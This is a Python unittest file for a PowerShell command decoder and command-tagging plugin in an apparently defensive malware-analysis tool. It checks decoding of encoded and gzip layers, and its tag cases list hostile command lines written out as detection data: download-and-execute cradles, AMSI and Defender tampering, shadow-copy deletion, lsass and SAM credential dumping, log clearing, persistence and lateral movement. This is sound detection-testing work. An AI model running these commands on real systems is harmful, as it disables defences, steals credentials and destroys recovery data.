"""Tests for the commands post-processor: -EncodedCommand decoding, FromBase64String literals, tags."""

from __future__ import annotations

import base64
import gzip
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from _post_fixtures import cleanup, make_ctx, run_plugin  # noqa: E402

from adapt.core.models import CommandEvent, ProcessInfo  # noqa: E402
from adapt.plugins.post._command_tags import TAGS, detect_interpreter, tag_text  # noqa: E402
from adapt.plugins.post._psdecode import find_encoded, is_enc_flag  # noqa: E402
from adapt.plugins.post.commands import Commands  # noqa: E402

OUTER = "Write-Output 'ADAPTTest_post'"
INNER = "Write-Output 'ADAPTTest_post_inner'"
PS_IMAGE = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
ABBREVIATIONS = ["e", "ec"] + ["encodedcommand"[:i] for i in range(2, len("encodedcommand") + 1)]


def b64u(text: str) -> str:
    """Base64 of UTF-16LE text, exactly what powershell -EncodedCommand expects."""
    return base64.b64encode(text.encode("utf-16-le")).decode()


def nested_script() -> str:
    return (f"$s=[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('{b64u(INNER)}')); "
            f"Write-Output $s")


def mixed_case(word: str) -> str:
    return "".join(ch.upper() if i % 2 else ch for i, ch in enumerate(word))


class DecoderTest(unittest.TestCase):
    def test_flag_abbreviations(self):
        self.assertEqual(len(ABBREVIATIONS), 15)
        for abbr in ABBREVIATIONS:
            with self.subTest(abbr=abbr):
                self.assertTrue(is_enc_flag(abbr))
                self.assertTrue(is_enc_flag(abbr.upper()))
        for bad in ("", "c", "ex", "encodeda", "encodedarguments", "encodedcommandx", "command", "nop"):
            with self.subTest(bad=bad):
                self.assertFalse(is_enc_flag(bad))

    def test_every_abbreviation_prefix_and_case(self):
        value = b64u(OUTER)
        for abbr in ABBREVIATIONS:
            for prefix in ("-", "/"):
                for variant in (abbr, abbr.upper(), mixed_case(abbr), abbr.capitalize()):
                    cmd = f"powershell.exe -NoProfile {prefix}{variant} {value}"
                    with self.subTest(cmd=cmd[:60]):
                        layers = find_encoded(cmd)
                        self.assertEqual(len(layers), 1)
                        self.assertEqual(layers[0].decoded, OUTER)
                        self.assertEqual(layers[0].method, "encodedcommand")
                        self.assertTrue(layers[0].fragment.lower().startswith(f"{prefix}{abbr}"))

    def test_value_forms(self):
        value = b64u(OUTER)
        for cmd in (f'powershell -enc "{value}"', f"powershell -enc '{value}'", f"powershell -EncodedCommand:{value}",
                    f"PowerShell.EXE /ENCODEDCOMMAND {value}", f"pwsh -ec {value}", f"p^owershell -e^nc {value}",
                    f"powershell \u2013enc {value}", f'cmd.exe /c "powershell -w hidden -e {value}"'):
            with self.subTest(cmd=cmd[:50]):
                layers = find_encoded(cmd)
                self.assertEqual([la.decoded for la in layers], [OUTER])
        # PowerShell context (the text is a PowerShell command without the interpreter name)
        self.assertEqual([la.decoded for la in find_encoded(f"-enc {value}", powershell_context=True)], [OUTER])

    def test_not_decoded(self):
        value = b64u(OUTER)
        for cmd in (f"powershell -EncodedArguments {value}", f"grep -e {value}", f"findstr -e {value} x.txt",
                    f"powershell -File {value}"):
            with self.subTest(cmd=cmd[:50]):
                self.assertEqual(find_encoded(cmd), [])

    def test_nested_frombase64(self):
        layers = find_encoded(f"powershell.exe -NoP -enc {b64u(nested_script())}")
        self.assertEqual([la.depth for la in layers], [1, 2])
        self.assertEqual(layers[0].decoded, nested_script())
        self.assertEqual(layers[1].decoded, INNER)
        self.assertEqual(layers[1].method, "frombase64string")
        self.assertTrue(layers[1].fragment.startswith("FromBase64String('"))

    def test_frombase64_gzip_and_binary(self):
        gz = base64.b64encode(gzip.compress(b"Write-Output 'ADAPTTest_post_gzip'", mtime=0)).decode()
        layers = find_encoded(f"$d=[Convert]::FromBase64String(\"{gz}\")")
        self.assertEqual(len(layers), 1)
        self.assertEqual(layers[0].method, "frombase64string+gzip")
        self.assertEqual(layers[0].decoded, "Write-Output 'ADAPTTest_post_gzip'")
        pe = base64.b64encode(b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00" * 4).decode()
        layers = find_encoded(f"[IO.File]::WriteAllBytes('x', [Convert]::FromBase64String('{pe}'))")
        self.assertEqual(len(layers), 1)
        self.assertTrue(layers[0].binary)
        self.assertIn("PE executable", layers[0].decoded)


class TagDictionaryTest(unittest.TestCase):
    CASES = [
        ("download", "powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://adapttest.example.com/a')\""),
        ("download", "certutil -urlcache -split -f http://adapttest.example.com/a.exe a.exe"),
        ("encoded", "powershell -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBi"),
        ("encoded", "[Convert]::FromBase64String($x)"),
        ("hidden_window", "powershell -w hidden -c Get-Date"),
        ("hidden_window", "powershell.exe -WindowStyle Hidden -File x.ps1"),
        ("execution_policy_bypass", "powershell -ExecutionPolicy Bypass -File x.ps1"),
        ("execution_policy_bypass", "powershell -ep bypass -c 1"),
        ("amsi_bypass", "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')"),
        ("defender_tamper", "Set-MpPreference -DisableRealtimeMonitoring $true"),
        ("defender_tamper", r"Add-MpPreference -ExclusionPath C:\ADAPTTest_post"),
        ("shadow_copy_delete", "vssadmin.exe delete shadows /all /quiet"),
        ("shadow_copy_delete", "wmic shadowcopy delete"),
        ("recovery_disable", "bcdedit /set {default} recoveryenabled no"),
        ("persistence_task", "schtasks /create /tn ADAPTTest_post /tr calc.exe /sc onlogon"),
        ("persistence_run_key", r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v ADAPTTest_post /d x"),
        ("service_install", r"sc create ADAPTTest_post binPath= C:\ADAPTTest_post.exe"),
        ("discovery", "whoami /all"),
        ("discovery", "net user"),
        ("lolbin", "mshta http://adapttest.example.com/a.hta"),
        ("lolbin", r"regsvr32 /s /u /i:x.sct scrobj.dll"),
        ("credential_access", r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\t\lsass.dmp full"),
        ("credential_access", r"reg save hklm\sam sam.save"),
        ("lateral_movement", r"psexec.exe \\host -s cmd.exe"),
        ("lateral_movement", "wmic /node:host process call create calc"),
        ("log_clear", "wevtutil cl Security"),
        ("log_clear", "Clear-EventLog -LogName System"),
        ("firewall_change", "netsh advfirewall set allprofiles state off"),
        ("user_creation", "net user adapttest_post P4ss /add"),
        ("archive_exfil", r"Compress-Archive -Path C:\data -DestinationPath out.zip"),
        ("invoke_expression", "iex $payload"),
        ("registry_modify", r"reg add HKCU\Software\ADAPTTest_post /v x /d 1 /f"),
        ("obfuscated", "$a=[char]0x41+[char]0x42+[char]0x43+[char]0x44+[char]0x45"),
    ]
    REQUIRED = {"download", "encoded", "hidden_window", "execution_policy_bypass", "amsi_bypass", "defender_tamper",
                "shadow_copy_delete", "recovery_disable", "persistence_task", "persistence_run_key", "service_install",
                "discovery", "lolbin", "credential_access", "lateral_movement", "log_clear", "firewall_change",
                "user_creation", "archive_exfil"}

    def test_dictionary_contains_required_tags(self):
        self.assertLessEqual(self.REQUIRED, set(TAGS))
        self.assertLessEqual(self.REQUIRED, {tag for tag, _ in self.CASES})

    def test_cases(self):
        for tag, cmd in self.CASES:
            with self.subTest(tag=tag, cmd=cmd):
                self.assertIn(tag, tag_text(cmd))

    def test_negative(self):
        self.assertEqual(tag_text(r"notepad.exe C:\ADAPTTest_post.txt"), [])
        tags = tag_text("net user adapttest_post P4ss /add")
        self.assertNotIn("discovery", tags, "account creation is not discovery")
        self.assertNotIn("encoded", tag_text("powershell -EncodedArguments SQBFAFgAIAAoAE4AZQB3AC0ATwBi"))
        self.assertEqual(tag_text("Write-Output 1", "powershell_decoded"), ["encoded"])

    def test_detect_interpreter(self):
        self.assertEqual(detect_interpreter(PS_IMAGE, ""), "powershell.exe")
        self.assertEqual(detect_interpreter("", r'"C:\Windows\System32\cmd.exe" /c dir'), "cmd.exe")
        self.assertEqual(detect_interpreter("", "wscript //nologo x.vbs"), "wscript.exe")
        self.assertEqual(detect_interpreter(r"C:\x\ADAPTTest_post.exe", ""), "adapttest_post.exe")
        self.assertEqual(detect_interpreter("", ""), "")


class CommandsPluginTest(unittest.TestCase):
    def setUp(self):
        self.ctx = make_ctx()
        self.outer_cmd = f"\"{PS_IMAGE}\" -NoProfile -w hidden -enc {b64u(nested_script())}"
        self.ctx.report.processes += [
            ProcessInfo(pid=100, name="ADAPTTest_post.exe", image=r"C:\t\ADAPTTest_post.exe",
                        command_line=r'"C:\t\ADAPTTest_post.exe"', in_tree=True, is_root=True,
                        start_time="2026-01-01T00:00:00Z"),
            ProcessInfo(pid=200, ppid=100, name="cmd.exe", image=r"C:\Windows\System32\cmd.exe",
                        command_line="cmd.exe /c whoami /all", in_tree=True),
            ProcessInfo(pid=300, ppid=200, name="powershell.exe", image=PS_IMAGE, command_line=self.outer_cmd,
                        in_tree=True, start_time="2026-01-01T00:00:05Z"),
            ProcessInfo(pid=400, ppid=100, name="conhost.exe", image=r"C:\Windows\System32\conhost.exe",
                        in_tree=True),
            ProcessInfo(pid=900, name="svchost.exe", image=r"C:\Windows\System32\svchost.exe",
                        command_line="svchost.exe -k netsvcs", in_tree=False),
        ]
        self.existing = CommandEvent(kind="script_static", command=f"powershell -w hidden -enc {b64u(OUTER)}",
                                     tags=["hidden_window", "custom_tag"], source="static:script")
        self.ctx.report.commands.append(self.existing)

    def tearDown(self):
        cleanup(self.ctx)

    def _by_kind(self, kind):
        return [c for c in self.ctx.report.commands if c.kind == kind]

    def test_process_events(self):
        run_plugin(Commands, self.ctx)
        procs = {c.pid: c for c in self._by_kind("process")}
        self.assertEqual(set(procs), {100, 200, 300}, "tree processes with a command line only")
        self.assertEqual(procs[200].interpreter, "cmd.exe")
        self.assertIn("discovery", procs[200].tags)
        self.assertEqual(procs[300].interpreter, "powershell.exe")
        self.assertEqual(procs[300].timestamp, "2026-01-01T00:00:05Z")
        self.assertEqual(procs[100].interpreter, "adapttest_post.exe")
        for tag in ("encoded", "hidden_window"):
            self.assertIn(tag, procs[300].tags)

    def test_decoded_layers(self):
        run_plugin(Commands, self.ctx)
        decoded = {c.decoded: c for c in self._by_kind("powershell_decoded")}
        self.assertIn(nested_script(), decoded)
        self.assertIn(INNER, decoded, "nested FromBase64String layer")
        self.assertIn(OUTER, decoded, "layer of the pre-existing static command")
        outer = decoded[nested_script()]
        self.assertEqual(outer.pid, 300)
        self.assertEqual(outer.interpreter, "powershell.exe")
        self.assertTrue(outer.command.lower().startswith("-enc "))
        self.assertEqual(outer.source, "post:commands")
        self.assertTrue(decoded[INNER].command.startswith("FromBase64String("))
        for ev in decoded.values():
            self.assertIn("encoded", ev.tags)

    def test_tags_merged_without_duplicates_and_idempotent(self):
        run_plugin(Commands, self.ctx)
        first = len(self.ctx.report.commands)
        run_plugin(Commands, self.ctx)
        self.assertEqual(len(self.ctx.report.commands), first, "re-running adds nothing")
        tags = self.existing.tags
        self.assertEqual(tags.count("hidden_window"), 1)
        self.assertEqual(tags.count("custom_tag"), 1)
        self.assertIn("encoded", tags)
        for ev in self.ctx.report.commands:
            self.assertEqual(len(ev.tags), len(set(ev.tags)), ev.command[:60])
        meta = self.ctx.report.meta["command_tags"]
        self.assertGreaterEqual(meta["encoded"], 4)
        self.assertEqual(meta["custom_tag"], 1)

    def test_budget(self):
        run_plugin(Commands, self.ctx, max_decoded=1)
        self.assertEqual(len(self._by_kind("powershell_decoded")), 1)

    def test_automatic_console_hosts_are_skipped(self):
        conhost = r"C:\Windows\System32\conhost.exe"
        self.ctx.report.processes += [
            ProcessInfo(pid=410, ppid=200, name="conhost.exe", image=conhost,
                        command_line="\\??\\C:\\WINDOWS\\system32\\conhost.exe 0x4", in_tree=True),
            ProcessInfo(pid=420, ppid=300, name="conhost.exe", image=conhost,
                        command_line="\\??\\C:\\Windows\\System32\\conhost.exe 0xffffffff -ForceV1", in_tree=True),
            ProcessInfo(pid=430, ppid=100, name="conhost.exe", image=conhost,
                        command_line="conhost.exe --headless cmd.exe /c whoami", in_tree=True),
        ]
        run_plugin(Commands, self.ctx)
        procs = {c.pid for c in self._by_kind("process")}
        self.assertNotIn(410, procs)
        self.assertNotIn(420, procs)
        self.assertIn(430, procs, "an explicit conhost --headless launch is a real command")

    def test_out_of_tree_without_processes(self):
        ctx = make_ctx()
        try:
            ctx.report.processes.append(ProcessInfo(pid=5, name="powershell.exe", image=PS_IMAGE,
                                                    command_line=f"powershell -enc {b64u(OUTER)}", in_tree=False))
            run_plugin(Commands, ctx)
            self.assertEqual(ctx.report.commands, [], "processes outside the tree are ignored")
            self.assertEqual(ctx.report.meta["command_tags"], {})
        finally:
            cleanup(ctx)


class ScriptSampleTest(unittest.TestCase):
    SCRIPT = ("# ADAPTTest_post benign test script\r\n"
              f"$cmd = \"powershell.exe -NoProfile -w hidden -enc {b64u(OUTER)}\"\r\n"
              f"$s = [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('{b64u(INNER)}'))\r\n"
              "Write-Output $s\r\n")

    def _run(self, data: bytes, events: bool = False, **options):
        ctx = make_ctx(name="ADAPTTest_post.ps1", category="script_ps1")
        try:
            Path(ctx.report.sample.path).write_bytes(data)
            run_plugin(Commands, ctx, **options)
            if events:
                return {c.decoded: c for c in ctx.report.commands if c.kind == "powershell_decoded"}
            return [(c.decoded, c.source) for c in ctx.report.commands if c.kind == "powershell_decoded"]
        finally:
            cleanup(ctx)

    def test_utf8_script(self):
        found = self._run(self.SCRIPT.encode("utf-8"))
        self.assertIn((OUTER, "post:commands:sample"), found)
        self.assertIn((INNER, "post:commands:sample"), found)

    def test_layers_carry_their_source_line(self):
        events = self._run(self.SCRIPT.encode("utf-8"), events=True)
        outer, inner = events[OUTER], events[INNER]
        self.assertEqual(outer.command, f"$cmd = \"powershell.exe -NoProfile -w hidden -enc {b64u(OUTER)}\"")
        self.assertTrue(inner.command.startswith("$s = [Text.Encoding]::Unicode.GetString("), inner.command)
        self.assertIn("hidden_window", outer.tags, "flag next to the encoded value is tagged")
        self.assertIn("encoded", outer.tags)
        self.assertNotIn("hidden_window", inner.tags)

    def test_two_layers_on_one_line(self):
        line = (f"powershell -enc {b64u(OUTER)}; "
                f"[Convert]::FromBase64String('{b64u(INNER)}')\r\n")
        events = self._run(line.encode("utf-8"), events=True)
        self.assertEqual(set(events), {OUTER, INNER})
        self.assertEqual(events[OUTER].command, line.strip())
        self.assertTrue(events[INNER].command.startswith("FromBase64String("), "second layer keeps its fragment")

    def test_utf16_bom_script(self):
        found = self._run(b"\xff\xfe" + self.SCRIPT.encode("utf-16-le"))
        self.assertEqual({d for d, _ in found}, {OUTER, INNER})

    def test_scan_disabled(self):
        self.assertEqual(self._run(self.SCRIPT.encode("utf-8"), scan_script_sample=False), [])


if __name__ == "__main__":
    unittest.main()
